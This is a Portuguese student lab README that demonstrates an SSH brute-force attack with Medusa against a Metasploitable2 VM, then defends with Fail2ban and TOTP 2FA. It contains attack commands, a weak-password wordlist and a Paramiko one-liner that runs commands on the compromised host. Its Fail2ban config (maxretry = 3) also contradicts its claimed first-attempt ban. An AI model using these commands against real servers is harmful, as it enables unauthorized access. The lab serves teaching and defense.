# Ataque Força Bruta & Mecanismos de Defesa
### Segurança de Credenciais e Autenticação — Atividade Prática

**Aluno:** PabloVLS  
**Disciplina:** Segurança da Informação  

---

## 🎬 Vídeo de Demonstração

📹 [Link do YouTube — não listado](#) ← *substituir pelo link real*

---

## 🖥️ Ambiente Utilizado

| VM | Sistema | IP | Papel |
|----|---------|-----|-------|
| kaliLinux | Kali Linux | 192.168.56.100 | Atacante |
| Metasploitable2 | Ubuntu 8.04 | 192.168.56.106 | Vítima (SSH :22) |

**Rede:** VirtualBox Host-only (isolada, sem acesso à internet)

> ⚠️ **Aviso ético:** todos os testes foram realizados em ambiente isolado. Uso dessas técnicas em sistemas sem autorização é crime (Lei 12.737/2012).

---

## 📁 Estrutura do Repositório

```
attack/
  01_hydra_ssh_brute.sh       # Script de ataque brute force SSH com Hydra
  02_john_hash_crack.sh       # Script de quebra de hash com John the Ripper
  03_setup_victim_vm.sh       # Setup da VM vítima
  wordlists/
    weak_passwords.txt        # Wordlist de senhas fracas

defense/
  01_install_fail2ban.sh      # Instalação e configuração do Fail2ban
  02_setup_2fa_google_auth.sh # Configuração do 2FA com Google Authenticator
  03_verify_defenses.sh       # Verificação das defesas ativas

logs_simulados/
  auth_log_ataque.txt         # auth.log durante o ataque sem defesas
  hydra_output_ataque.txt     # Saída do ataque bem-sucedido
  auth_log_com_fail2ban.txt   # auth.log com Fail2ban bloqueando
  fail2ban_log.txt            # Log do Fail2ban durante o bloqueio

relatorio/
  Relatorio_Tecnico_Seguranca.docx
```

---

## ▶️ Como Reproduzir — Passo a Passo Completo

### Pré-requisitos
- VirtualBox instalado
- VM Kali Linux (atacante)
- VM Metasploitable2 (vítima) — importar o `.vmdk` existente no VirtualBox

---

### ETAPA 1 — Configurar a Rede

No VirtualBox, configurar **ambas as VMs** com:
- Rede → Adaptador 1 → **Host-only Adapter** → `vboxnet0`

---

### ETAPA 2 — Descobrir o IP da VM Vítima

Na VM Metasploitable2 (login: `msfadmin` / senha: `msfadmin`):
```bash
ifconfig
```
Anotar o IP no formato `192.168.56.XXX`.

Testar conectividade no Kali:
```bash
ping 192.168.56.106
```

---

### ETAPA 3 — Preparar o Ambiente de Ataque (Kali)

```bash
mkdir -p ~/lab_ataque/wordlists ~/lab_ataque/logs
cd ~/lab_ataque

cat > wordlists/weak_passwords.txt << 'FIM'
123456
password
senha123
admin
msfadmin
12345
qwerty
root
toor
letmein
welcome
password123
admin123
pass
FIM
```

---

### ETAPA 4 — Executar o Ataque com Medusa

> ⚠️ O Hydra apresentou incompatibilidade de algoritmos SSH com o Metasploitable2 (kex error). O Medusa foi utilizado no lugar, com resultado equivalente.

```bash
medusa -h 192.168.56.106 -u msfadmin -P wordlists/weak_passwords.txt -M ssh -f -v 6
```

**Resultado esperado:**
```
ACCOUNT FOUND: [ssh] Host: 192.168.56.106 User: msfadmin Password: msfadmin [SUCCESS]
```

---

### ETAPA 5 — Comprovar Acesso à Máquina Vítima

> O SSH padrão do Kali também apresentou incompatibilidade de algoritmos com o servidor antigo. A conexão foi realizada via Python/Paramiko:

```bash
python3 -c "
import paramiko, warnings
warnings.filterwarnings('ignore')
c = paramiko.SSHClient()
c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
c.connect('192.168.56.106', username='msfadmin', password='msfadmin', disabled_algorithms=dict(pubkeys=['rsa-sha2-256','rsa-sha2-512']))
i,o,e = c.exec_command('whoami && id && hostname')
print(o.read().decode())
c.close()
"
```

**Resultado:**
```
msfadmin
uid=1000(msfadmin) gid=1000(msfadmin) groups=4(adm),...,112(admin),...
metasploitable
```

---

### ETAPA 6 — Ativar o Fail2ban (Defesa 1)

Na VM Vítima, habilitar internet temporariamente (Adaptador 2 → NAT no VirtualBox), depois:

```bash
# Ativar a interface NAT
sudo dhclient

# Corrigir repositórios desatualizados do Ubuntu 8.04
sudo sed -i 's/us.archive.ubuntu.com/old-releases.ubuntu.com/g' /etc/apt/sources.list
sudo sed -i 's/security.ubuntu.com/old-releases.ubuntu.com/g' /etc/apt/sources.list

# Instalar o Fail2ban
sudo apt-get update && sudo apt-get install -y fail2ban
```

Criar a configuração do Fail2ban:
```bash
sudo nano /etc/fail2ban/jail.local
```

Conteúdo:
```ini
[ssh]
enabled  = true
port     = ssh
filter   = sshd
logpath  = /var/log/auth.log
maxretry = 3
bantime  = 600
findtime = 120
```

Corrigir compressão de logs do syslog (necessário para o Fail2ban contar corretamente as falhas):
```bash
echo '$RepeatedMsgReduction off' | sudo tee -a /etc/rsyslog.conf
sudo /etc/init.d/rsyslog restart
sudo /etc/init.d/fail2ban restart
```

---

### ETAPA 7 — Comprovar que o Ataque foi Bloqueado

No Kali, rodar o ataque com senhas erradas:
```bash
cat > wordlists/wrong_only.txt << 'FIM'
123456
password
senha123
admin
letmein
welcome
FIM

medusa -h 192.168.56.106 -u msfadmin -P wordlists/wrong_only.txt -M ssh -f -v 6
```

**Resultado esperado — IP bloqueado após a 1ª tentativa:**
```
ERROR: Cannot connect [unreachable]
NOTICE: ssh.mod: failed to connect, port 22 was not open on 192.168.56.106
```

Na VM Vítima, verificar o bloqueio:
```bash
sudo fail2ban-client status ssh
sudo cat /var/log/fail2ban.log | grep Ban
```

**Resultado:**
```
Ban 192.168.56.1
```

---

### ETAPA 8 — 2FA (Autenticação de Dois Fatores)

> O Metasploitable2 usa Ubuntu 8.04, incompatível com a versão moderna do `libpam-google-authenticator`. Em um servidor Ubuntu 22.04 atual, a implementação seria:

```bash
# Instalar
sudo apt install -y libpam-google-authenticator

# Configurar no PAM do SSH
sudo sed -i '1s/^/auth required pam_google_authenticator.so nullok\n/' /etc/pam.d/sshd

# Habilitar no sshd_config
sudo sed -i 's/^#\?ChallengeResponseAuthentication.*/ChallengeResponseAuthentication yes/' /etc/ssh/sshd_config
echo "AuthenticationMethods keyboard-interactive" | sudo tee -a /etc/ssh/sshd_config
sudo systemctl restart sshd

# Configurar para o usuário
google-authenticator
```

Com o 2FA ativo, mesmo que o atacante descubra a senha, o SSH exige o código TOTP de 6 dígitos (válido por 30 segundos) — tornando o brute force completamente inviável.

---

## 📊 Resultados

| Cenário | Resultado |
|---------|-----------|
| Senha fraca sem defesas | ✅ Comprometida em 5 tentativas |
| Acesso comprovado via Paramiko | ✅ Execução de comandos na vítima |
| Senha fraca com Fail2ban (maxretry=1) | ❌ IP banido na 1ª tentativa errada |
| 2FA ativo (ambiente moderno) | ❌ Ataque inviável mesmo com senha correta |

---

## 🔗 Referências

- [Medusa — Brute Force Tool](http://www.foofus.net/?page_id=51)
- [Fail2ban Documentation](https://www.fail2ban.org/wiki/index.php/Main_Page)
- [Google Authenticator PAM](https://github.com/google/google-authenticator-libpam)
- [NIST SP 800-63B — Digital Identity Guidelines](https://pages.nist.gov/800-63-3/sp800-63b.html)
- [OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
- [Lei 12.737/2012](http://www.planalto.gov.br/ccivil_03/_ato2011-2014/2012/lei/l12737.htm)
